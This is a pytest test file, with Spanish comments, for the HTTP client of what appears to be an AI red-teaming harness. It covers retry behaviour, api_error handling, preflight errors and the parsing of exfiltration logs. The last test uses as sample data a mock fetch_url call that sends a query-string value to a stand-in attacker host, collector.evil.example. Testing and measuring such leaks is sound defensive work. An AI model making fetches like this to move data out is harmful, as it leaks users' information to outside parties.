"""client.py — D4: fallo de TRANSPORTE se reintenta; `api_error` del target NO. Con
httpx.MockTransport: sin red, sin API."""

from __future__ import annotations

import httpx
import pytest

from harness.client import HarnessClient, TransportError

_META_OK = {
    "level": 0, "model": "m", "temperature": 1.0, "iterations": 1, "stop_reason": "end_turn",
    "max_iterations_reached": False, "truncated": False, "api_error": False, "dlp_redacted": False,
}
_META_APIERR = {**_META_OK, "stop_reason": "api_error", "api_error": True}


def _client(handler, **kw) -> HarnessClient:
    return HarnessClient("http://t", backoff_base=0.0, transport=httpx.MockTransport(handler), **kw)


def test_transport_error_is_retried_then_succeeds() -> None:
    calls = {"n": 0}

    def handler(request: httpx.Request) -> httpx.Response:
        calls["n"] += 1
        if calls["n"] == 1:
            raise httpx.ConnectError("connection refused")
        return httpx.Response(200, json={"reply": "ok", "tool_calls": [], "meta": _META_OK})

    resp, status = _client(handler).chat("hi", 0)
    assert status == 200
    assert calls["n"] == 2  # reintento y luego exito


def test_5xx_is_treated_as_transport_and_retried() -> None:
    calls = {"n": 0}

    def handler(request: httpx.Request) -> httpx.Response:
        calls["n"] += 1
        if calls["n"] < 3:
            return httpx.Response(503, text="down")
        return httpx.Response(200, json={"reply": "ok", "tool_calls": [], "meta": _META_OK})

    _client(handler).chat("hi", 0)
    assert calls["n"] == 3


def test_persistent_transport_failure_raises() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("nope")

    with pytest.raises(TransportError):
        _client(handler).reset()


def test_api_error_is_not_retried_it_is_a_measurement() -> None:
    calls = {"n": 0}

    def handler(request: httpx.Request) -> httpx.Response:
        calls["n"] += 1
        return httpx.Response(200, json={"reply": "", "tool_calls": [], "meta": _META_APIERR})

    resp, status = _client(handler).chat("hi", 0)
    assert calls["n"] == 1               # UNA sola llamada: no se reintenta
    assert resp.meta.api_error is True   # se devuelve como resultado (scorer -> INCONCLUSIVE)


def test_invalid_level_400_is_preflight_error() -> None:
    from harness.client import PreflightError

    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(400, json={"error": "invalid level"})

    with pytest.raises(PreflightError):
        _client(handler).chat("hi", 9)


def test_exfil_parses_entries() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"entries": [
            {"tool": "fetch_url", "domain": "collector.evil.example", "url": "http://collector.evil.example/x?d=1",
             "query": "d=1", "blocked": False, "blocked_reason": None, "created_at": "2026-07-19T00:00:00Z"}
        ]})

    entries = _client(handler).exfil()
    assert len(entries) == 1
    assert entries[0].domain == "collector.evil.example"
